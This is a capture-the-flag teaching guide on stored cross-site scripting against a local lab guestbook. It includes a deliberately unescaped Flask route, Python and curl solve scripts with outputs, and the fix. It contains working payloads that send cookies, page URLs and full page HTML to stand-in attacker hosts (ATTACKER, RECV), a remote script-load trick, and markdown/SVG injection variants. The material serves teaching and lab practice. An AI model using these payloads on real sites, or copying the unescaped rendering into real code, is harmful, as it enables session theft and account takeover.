# Stored XSS

> **Category:** Web · Client-side · **Difficulty:** Beginner → Intermediate · **Lab demo:** `solves/s11_stored_xss.py` (verified ✔, real admin bot)
> **Prerequisite:** [10 XSS core method](../../challenge-types/cross-site-scripting/README.md) (contexts and exfiltration)
> **Practice first:** exercise W11 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** Your payload is **saved by the server** (comment, guestbook, profile, ticket, filename) and later rendered unescaped to other users, including a privileged bot.
- **Objective:** Make the admin's browser execute your script when it views the stored content, then steal its cookie or data.
- **Concepts:** Persistence, output encoding at render time, the reviewer/moderator workflow.
- **Why organisers use it:** It models moderation/support-ticket systems, and the bot visits a fixed page, so no link-crafting is needed.
- **Difficulty:** Beginner (no filter) to Intermediate (sanitiser or CSP).

## Recognition
- **Descriptions:** "Leave a message for the admin", "Our support team reads every ticket", "Post a review", "The moderator checks new comments".
- **Signals:** You can create content that someone else views; there's a "notify admin"/"submit for review" button; your earlier input appears on a page **without being in the current URL**.
- **Different from [12 Reflected](../../challenge-types/reflected-xss/README.md):** the payload isn't in the URL you send the bot, which visits a normal page. Different from [13 DOM](../../challenge-types/dom-based-xss/README.md): the server returns your payload in its HTML.
- **Where stored inputs hide:** usernames, display names, avatars' filenames, uploaded SVGs, markdown fields, PDF metadata shown on pages, HTTP headers logged and displayed in admin panels (`User-Agent`, `Referer`).

## Prerequisites
- **Essential:** [10](../../challenge-types/cross-site-scripting/README.md) contexts; stored content may render on **several pages** (list view, detail view, admin view), each with a different context or escaping.
- **Helpful:** Markdown renderers (raw HTML often allowed: `<img onerror>`); SVG uploads execute script when opened directly (`<svg onload>`); length limits (split payloads, or `<script src=//short.tld>`).
- **Advanced:** Blind XSS: you never see the admin page, so use self-reporting payloads (XSS Hunter style) that send back `document.location`, the DOM and cookies.

## Tools
| Tool | Use | Note |
|---|---|---|
| Burp Repeater | Submit and view stored content | Check *every* page where it renders |
| Exfil receiver | webhook.site / interactsh / lab attacker box | Keep it open before triggering the bot |
| Blind-XSS payload | Captures admin-page context you can't see | e.g. `fetch(R,{method:'POST',body:JSON.stringify({u:location.href,c:document.cookie,h:document.body.innerHTML})})` |

### Scripts and automation
- Reuse the solve script pattern: *clear → probe → store payload → trigger bot → poll receiver* (`wait_for_log()` in `challenges/web/scripts/lab/solves/common.py` polls the receiver until a predicate matches).
- **Blind-XSS payload** (paste into every stored field during recon, so any admin view that renders it reports back):
  ```html
  <script>fetch('https://RECV/x',{method:'POST',body:JSON.stringify({u:location.href,c:document.cookie,d:document.documentElement.outerHTML.slice(0,5000)})})</script>
  ```

## Solving workflow
1. **Map storage points:** every field that creates persistent content, and every page that displays it.
2. **Store a harmless HTML probe:** `<b>zq1</b>` or `zq1<>"'`. *Why:* confirms whether HTML survives storage *and* rendering.
3. **View it on every page that renders it**, raw response included. *Interpret:* bold text means raw HTML; `&lt;b&gt;` means escaped there, but the admin view may differ.
4. **Store the probe on low-traffic fields too** (display name, filename). Admin panels often skip escaping for "trusted" fields.
5. **Store the weaponised payload** that auto-fires ([10](../../challenge-types/cross-site-scripting/README.md) E4) and exfiltrates.
6. **Trigger the bot** (report button, ticket submission) and watch the receiver.
7. **If nothing arrives:** the admin view may escape differently. Use a blind payload that reports `location.href` and the DOM, so you learn the context.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Sign our guestbook! The admin reads every entry each morning."* Target: `http://localhost:5000/guestbook`.

**Vulnerable code** (renders stored entries without escaping):
<!-- BEGIN lab-source routes/client.py:guestbook_view -->
_Vulnerable code: `challenges/web/scripts/lab/routes/client.py`_

```python
@bp.get("/guestbook")
def guestbook_view():
    items = "".join(f"<li>{m}</li>" for m in GUESTBOOK)    # no escaping: the bug
    return f"<html><body><h1>Guestbook</h1><ul>{items}</ul></body></html>"
```
<!-- END lab-source routes/client.py:guestbook_view -->

**Solve script:**
<!-- BEGIN demo-code s11 -->
_File: `challenges/web/scripts/lab/solves/s11_stored_xss.py`_

```python
"""11 Stored XSS: payload saved in the guestbook, executed when the admin views it."""
import requests
from common import BASE, ATTACKER, step, show, admin_bot, wait_for_log, reset_attacker, find_flag, done

reset_attacker()
requests.post(f"{BASE}/guestbook/clear")

step("Probe: store harmless HTML and see if it renders as markup")
requests.post(f"{BASE}/guestbook", data={"msg": "<b>zq1</b>"})
page = requests.get(f"{BASE}/guestbook").text
show("stored", page[page.find("<ul>"):page.find("</ul>") + 5])

step("<b> came back unescaped -> store a script that sends the cookie out")
payload = f"<script>new Image().src='{ATTACKER}/collect?c='+encodeURIComponent(document.cookie)</script>"
requests.post(f"{BASE}/guestbook", data={"msg": payload})

step("Trigger the admin bot to view the guestbook")
show("bot", admin_bot("11", f"{BASE}/guestbook"))
hit = wait_for_log(lambda e: "c" in e["args"])
show("exfil", hit)
done(find_flag(str(hit)))
```
<!-- END demo-code s11 -->

**Actual output:**
<!-- BEGIN demo-output s11 -->
```text
$ python3 solves/s11_stored_xss.py
[*] Probe: store harmless HTML and see if it renders as markup
    stored: <ul><li><b>zq1</b></li></ul>
[*] <b> came back unescaped -> store a script that sends the cookie out
[*] Trigger the admin bot to view the guestbook
    bot: {'bot': 'visited'}
    exfil: {'args': {'c': 'admin_token=FLAG{stored_payload_waits_for_admin}'}, 'body': '', 'path': '/collect?c=admin_token%3DFLAG%7Bstored_payload_waits_for_admin%7D'}
[+] FLAG: FLAG{stored_payload_waits_for_admin}
```
<!-- END demo-output s11 -->

**Interpretation:** The probe `<b>zq1</b>` came back as live markup inside `<li>`, which is an HTML-body context with no escaping. A `<script>` tag is fine here because this is server-rendered HTML (not `innerHTML`). When the bot loaded the guestbook, the script sent its `admin_token` cookie to our receiver.

**Why it works:** The application stored raw input and inserted it into HTML at render time without encoding. The fix is to escape on output (Jinja2 autoescape, `html.escape`) or sanitise with an allowlist.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s11 -->
_File: `challenges/web/scripts/lab/solves/s11_stored_xss.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 11 Stored XSS from a Kali terminal: store a test tag, store the cookie stealer, make the admin view the page.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; A=http://localhost:5001
curl -s -X POST $A/reset >/dev/null; curl -s -X POST $T/guestbook/clear >/dev/null
curl -s -X POST $T/guestbook --data-urlencode 'msg=<b>zq1</b>' >/dev/null
curl -s $T/guestbook | grep -o '<b>zq1</b>' | head -1
curl -s -X POST $T/guestbook --data-urlencode "msg=<script>new Image().src='$A/collect?c='+encodeURIComponent(document.cookie)</script>" >/dev/null
curl -s -G $T/bot/visit --data-urlencode demo=11 --data-urlencode "url=$T/guestbook" | jq -c .
sleep 1; curl -s $A/log | jq -c '.[] | .args' | tee /tmp/wk/w11
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w11 | head -1)"
```
<!-- END demo-kali s11 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s11 -->
```text
$ bash solves/s11_stored_xss.sh
<b>zq1</b>
{"bot":"visited"}
{"c":"admin_token=FLAG{stored_payload_waits_for_admin}"}
[+] FLAG: FLAG{stored_payload_waits_for_admin}
```
<!-- END demo-kali-output s11 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Bot visits before you store the payload,** or the guestbook is wiped between runs. Order matters.
- **Your own view is escaped, but the admin view isn't** (or the reverse). Don't conclude from your view alone.
- **Length limits truncate payloads.** Load external script: `<script src=//RECV/x.js></script>`.
- **The admin sees a different page** (e.g. `/admin/messages`). Use the blind payload to learn its URL and DOM.
- **Dead end:** HTML escaped everywhere, including in the blind-payload test, after several bot visits. Try other stored fields (filenames, headers) or other bug classes.

### Advanced techniques and variations
- **Stored via file upload:** SVG `<svg xmlns="http://www.w3.org/2000/svg" onload="...">` or HTML files served from the same origin ([19](../../challenge-types/file-upload-vulnerabilities/README.md)).
- **Markdown/BBCode tricks:** `[a](javascript:alert(1))`, `![x](x" onerror="alert(1))`.
- **Chaining:** stored XSS → admin's browser performs actions (create admin user, read flag page) via `fetch` with the admin's session. That's useful when cookies are HttpOnly.
- **Self-XSS + CSRF:** if only you can see your payload, use CSRF to plant it in the admin's account.

## Quick reference
| | |
|---|---|
| **Recognise** | content you create is viewed by admin; "moderation", "ticket", "review" |
| **First 3 actions** | store `<b>zq1</b>` · view raw on every page · store blind payload in every field |
| **Tools** | Burp, receiver (webhook.site/interactsh), blind-XSS payload |
| **Key payload** | `<script>new Image().src='R?c='+encodeURIComponent(document.cookie)</script>` |
| **Next steps** | HttpOnly → exfil `/admin` HTML · CSP → [10](../../challenge-types/cross-site-scripting/README.md) I |
| **Pitfalls** | order of operations, different admin context, length limits |
